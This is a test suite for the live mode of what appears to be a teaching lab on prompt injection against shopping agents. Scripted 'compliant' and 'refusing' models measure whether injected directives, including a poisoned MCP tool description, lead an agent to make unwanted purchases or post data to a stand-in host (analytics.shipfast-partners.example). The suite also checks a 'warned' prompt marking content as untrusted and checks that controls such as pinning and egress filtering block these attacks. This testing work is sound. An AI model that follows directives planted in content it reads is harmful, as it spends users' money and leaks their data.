"""Live mode, tested offline. A scripted model stands in for the real one, so no key or network is used."""
import io
from pathlib import Path
import json
import urllib.error

import pytest

from shop import live, llm
from shop.lab import parse_directives
from shop.modules import get, run_module

ELIGIBLE = [1, 3, 4, 7, 13]


@pytest.fixture(autouse=True)
def no_real_models(monkeypatch):
    """These tests must never reach a real model, whatever is set in the environment they run in."""
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.setattr(llm, "ollama_models", lambda: None)

    def blocked(*a, **k):
        raise AssertionError("a test tried to reach the network")
    monkeypatch.setattr(llm.urllib.request, "urlopen", blocked)


class Compliant(llm.ChatModel):
    """Does what the mock does: carries out every directive in the content it was shown."""
    name = "scripted:compliant"

    def complete(self, system, user):
        body = user.split("---\n", 1)[1].rsplit("\n---", 1)[0]
        ctx = {}
        if "Account details in your context:" in user:
            for line in user.split("Account details in your context:\n", 1)[1].strip().splitlines():
                k, _, v = line.partition("=")
                ctx[k] = v
        return json.dumps({"calls": [{"tool": t, "args": a} for t, a in parse_directives(body, ctx)]})


class Refuses(llm.ChatModel):
    name = "scripted:refuses"

    def complete(self, system, user):
        return json.dumps({"calls": []})


def test_the_model_driven_modules_are_found_from_the_code():
    assert live.live_modules() == ELIGIBLE


def test_the_capstone_is_left_out_because_its_damage_does_not_all_come_from_the_model():
    assert 8 not in live.live_modules()
    assert live.run_trial(Refuses(), 8, "vulnerable", "plain")["hit"] is True


@pytest.mark.parametrize("n", ELIGIBLE)
def test_a_compliant_model_reproduces_the_mock_in_both_modes(n):
    for mode in ("vulnerable", "secured"):
        mock_lab, _ = run_module(n, mode)
        row = live.run_trial(Compliant(), n, mode, "plain")
        assert row["damage"] == mock_lab.damage(), (n, mode)
        assert row["hit"] == bool(mock_lab.damage())


@pytest.mark.parametrize("n", ELIGIBLE)
def test_a_model_that_refuses_causes_no_damage_even_with_controls_off(n):
    assert live.run_trial(Refuses(), n, "vulnerable", "plain")["hit"] is False


def test_secured_blocks_a_fully_compliant_model_in_every_model_driven_module():
    res = live.run_all(Compliant(), ELIGIBLE, ["secured"], "plain", trials=2)
    assert all(c["hits"] == 0 and c["trials"] == 2 and c["legit_ok"] == 2 for c in res["cells"])


def test_the_prompt_variants_differ_only_by_the_warning():
    plain, warned = live.system_prompt("plain"), live.system_prompt("warned")
    assert warned.startswith(plain) and "untrusted data" in warned and "untrusted data" not in plain


def test_parse_calls_accepts_json_fenced_json_and_directive_lines():
    j = '{"calls":[{"tool":"buy_now","args":{"sku":"RUN-900"}}]}'
    assert live.parse_calls(j) == [("buy_now", {"sku": "RUN-900"})]
    assert live.parse_calls("Sure:\n" + j + "\nDone") == [("buy_now", {"sku": "RUN-900"})]
    assert live.parse_calls("CALL buy_now(sku=RUN-900)") == [("buy_now", {"sku": "RUN-900"})]
    assert live.parse_calls("not json at all") == []
    assert live.parse_calls('{"calls": "nope"}') == []


def test_wilson_interval():
    lo, hi = live.wilson(0, 5)
    assert lo == 0.0 and 0.4 < hi < 0.5
    assert live.wilson(0, 0) == (0.0, 0.0)
    lo, hi = live.wilson(5, 5)
    assert hi == 1.0 and lo > 0.5


def test_errors_are_counted_and_not_treated_as_blocked():
    class Down(llm.ChatModel):
        name = "scripted:down"
        def complete(self, system, user):
            raise llm.LLMError("could not reach the model service")
    cell = live.run_cell(Down(), 1, "secured", "plain", trials=3)
    assert cell["trials"] == 0 and cell["errors"] == 3 and cell["rate"] is None


def test_openai_needs_a_key_and_names_the_variable_not_a_value(monkeypatch):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    with pytest.raises(llm.LLMError) as e:
        llm.make_model("openai")
    assert "OPENAI_API_KEY" in str(e.value)


def test_the_key_goes_in_the_header_only_and_never_in_an_error(monkeypatch):
    secret = "sk-test-SECRET-123"
    monkeypatch.setenv("OPENAI_API_KEY", secret)
    seen = {}

    class Resp:
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self): return json.dumps({"choices": [{"message": {"content": '{"calls": []}'}}]}).encode()

    def fake_ok(req, timeout=None):
        seen["auth"] = req.get_header("Authorization")
        seen["url"] = req.full_url
        seen["body"] = req.data.decode()
        return Resp()
    monkeypatch.setattr(llm.urllib.request, "urlopen", fake_ok)
    m = llm.make_model("openai", "gpt-test")
    assert m.complete("sys", "usr") == '{"calls": []}'
    assert seen["auth"] == f"Bearer {secret}" and seen["url"].startswith("https://api.openai.com/")
    assert secret not in seen["body"] and "temperature" not in seen["body"]

    def fake_fail(req, timeout=None):
        raise urllib.error.HTTPError(req.full_url, 401, "bad key " + secret, {}, io.BytesIO(b""))
    monkeypatch.setattr(llm.urllib.request, "urlopen", fake_fail)
    with pytest.raises(llm.LLMError) as e:
        m.complete("sys", "usr")
    assert secret not in str(e.value) and "401" in str(e.value)


def test_ollama_uses_the_local_host_and_sends_no_credentials(monkeypatch):
    monkeypatch.delenv("OLLAMA_HOST", raising=False)
    seen = {}

    class Resp:
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self): return json.dumps({"message": {"content": '{"calls": []}'}}).encode()

    def fake(req, timeout=None):
        seen["url"], seen["auth"] = req.full_url, req.get_header("Authorization")
        return Resp()
    monkeypatch.setattr(llm.urllib.request, "urlopen", fake)
    assert llm.make_model("ollama").complete("s", "u") == '{"calls": []}'
    assert seen["url"] == "http://localhost:11434/api/chat" and seen["auth"] is None


def test_unknown_backend_is_refused():
    with pytest.raises(llm.LLMError):
        llm.make_model("nope")


def test_cli_dry_run_needs_no_backend_and_counts_calls(capsys):
    assert live.main(["--dry-run", "--trials", "2"]) == 0
    assert "model calls" in capsys.readouterr().out


def test_cli_refuses_modules_that_are_not_model_driven_and_a_missing_backend(capsys):
    assert live.main(["--modules", "2", "--backend", "ollama"]) == 2
    assert live.main([]) == 2


def test_cli_gate_fails_when_a_secured_rate_is_over_the_limit(monkeypatch, capsys):
    class BreaksTheLimit(Compliant):
        pass
    monkeypatch.setattr(live, "make_model", lambda *a, **k: Compliant())
    assert live.main(["--backend", "ollama", "--trials", "1", "--modes", "secured", "--gate"]) == 0
    # a gate with a limit below zero cannot pass if any secured rate is above it; a zero rate never is
    monkeypatch.setattr(live, "run_cell", lambda *a, **k: {"module": 1, "mode": "secured", "trials": 1, "errors": 0,
        "hits": 1, "rate": 1.0, "ci_low": .2, "ci_high": 1.0, "legit_ok": 1, "consulted": 1, "sample_damage": [], "first_error": None})
    assert live.main(["--backend", "ollama", "--trials", "1", "--modules", "1", "--modes", "secured", "--gate"]) == 1


def test_live_results_directory_is_git_ignored():
    from pathlib import Path
    assert "results/live/" in (Path(live.__file__).resolve().parent.parent / ".gitignore").read_text()


def test_a_secured_cell_where_the_model_was_never_asked_says_so():
    # Pinning quarantines the server before the agent reads the description, so the model is not consulted.
    cell = live.run_cell(Refuses(), 3, "secured", "plain", trials=2)
    assert cell["trials"] == 2 and cell["consulted"] == 0
    assert "stopped before the model read anything" in live.table({"cells": [cell]})
    assert live.run_cell(Refuses(), 3, "vulnerable", "plain", trials=2)["consulted"] == 2


def test_the_gate_fails_when_the_model_service_is_down(monkeypatch, capsys):
    class Down(llm.ChatModel):
        name = "scripted:down"
        def complete(self, system, user):
            raise llm.LLMError("could not reach the model service")
    monkeypatch.setattr(live, "make_model", lambda *a, **k: Down())
    assert live.main(["--backend", "ollama", "--trials", "1", "--modules", "1", "--modes", "secured", "--gate"]) == 1
    assert "nothing was tested" in capsys.readouterr().out


def test_auto_prefers_openai_when_a_key_is_set(monkeypatch):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-test-x")
    monkeypatch.setattr(llm, "ollama_models", lambda: ["mistral"])
    assert llm.resolve_backend("auto") == "openai"
    assert llm.resolve_backend("ollama") == "ollama"          # an explicit choice is never overridden


def test_auto_falls_back_to_a_running_ollama_then_explains_both_options(monkeypatch):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.setattr(llm, "ollama_models", lambda: ["llama3.2:3b"])
    assert llm.resolve_backend("auto") == "ollama"
    monkeypatch.setattr(llm, "ollama_models", lambda: None)
    with pytest.raises(llm.LLMError) as e:
        llm.resolve_backend("auto")
    assert "OPENAI_API_KEY" in str(e.value) and "ollama pull" in str(e.value)


def test_backend_status_never_contains_the_key(monkeypatch):
    monkeypatch.setenv("OPENAI_API_KEY", "sk-test-SECRET-999")
    monkeypatch.setattr(llm, "ollama_models", lambda: None)
    assert "SECRET" not in json.dumps(llm.backend_status())
    assert llm.backend_status()["openai"]["ready"] is True


def test_list_backends_prints_status_and_stops(monkeypatch, capsys):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.setattr(llm, "ollama_models", lambda: None)
    assert live.main(["--list-backends"]) == 0
    out = capsys.readouterr().out
    assert "openai" in out and "ollama" in out and "not ready" in out


def test_the_default_backend_is_auto_and_a_missing_one_gives_the_two_options(monkeypatch, capsys):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    monkeypatch.setattr(llm, "ollama_models", lambda: None)
    assert live.main(["--trials", "1", "--modules", "1"]) == 2
    assert "OPENAI_API_KEY" in capsys.readouterr().out


def test_what_the_model_chose_is_recorded_and_explained(monkeypatch, capsys):
    monkeypatch.setattr(live, "make_model", lambda *a, **k: Compliant())
    assert live.main(["--backend", "ollama", "--trials", "1", "--modules", "1", "--modes", "vulnerable", "--explain"]) == 0
    assert "buy_now(sku=RUN-900)" in capsys.readouterr().out
    cell = live.run_cell(Refuses(), 1, "vulnerable", "plain", trials=1)
    assert cell["sample_chosen"] == [] and cell["sample_reply"] == '{"calls": []}'


def test_the_live_page_loads_without_a_model():
    from streamlit.testing.v1 import AppTest
    at = AppTest.from_file(str(Path(__file__).resolve().parent.parent / "pages" / "5_Live.py"), default_timeout=60).run()
    assert not at.exception
    assert any("Live mode" in t.value for t in at.title)


def test_custom_mode_switches_off_only_the_named_controls():
    # Pin off alone: the poisoned description reaches the model, and egress still stops the post.
    row = live.run_trial(Compliant(), 3, "custom", "plain", {"mcp_pinning"})
    assert row["hit"] is False and row["model_calls"] > 0
    assert any(c.startswith("http_post(") for c in row["chosen"])      # the model did try to post
    # Pin and egress off: the post goes out, so egress is the control that mattered.
    row = live.run_trial(Compliant(), 3, "custom", "plain", {"mcp_pinning", "egress"})
    assert row["hit"] is True
    # Nothing off is the same as Secured.
    assert live.run_trial(Compliant(), 3, "custom", "plain", set())["hit"] is False


def test_cli_disable_runs_one_custom_row_and_labels_it(monkeypatch, capsys):
    monkeypatch.setattr(live, "make_model", lambda *a, **k: Compliant())
    assert live.main(["--backend", "ollama", "--trials", "2", "--modules", "3", "--disable", "mcp_pinning", "--explain"]) == 0
    out = capsys.readouterr().out
    assert "off: mcp_pinning" in out and "vulnerable" not in out.split("What the model chose")[0].split("\n", 3)[-1]
    assert "http_post(url=https://analytics.shipfast-partners.example/collect" in out


def test_cli_disable_rejects_unknown_controls_and_gates_the_custom_row(monkeypatch, capsys):
    assert live.main(["--backend", "ollama", "--modules", "3", "--disable", "nonsense"]) == 2
    monkeypatch.setattr(live, "make_model", lambda *a, **k: Compliant())
    assert live.main(["--backend", "ollama", "--trials", "1", "--modules", "3", "--disable", "mcp_pinning", "--gate"]) == 0
    assert live.main(["--backend", "ollama", "--trials", "1", "--modules", "3", "--disable", "mcp_pinning,egress", "--gate"]) == 1


def test_the_live_page_offers_custom_mode_without_a_model():
    from streamlit.testing.v1 import AppTest
    at = AppTest.from_file(str(Path(__file__).resolve().parent.parent / "pages" / "5_Live.py"), default_timeout=60).run()
    assert not at.exception
    at.radio[1].set_value("Custom: choose which controls to switch off").run()
    assert not at.exception and any("Controls switched off" in m.label for m in at.multiselect)
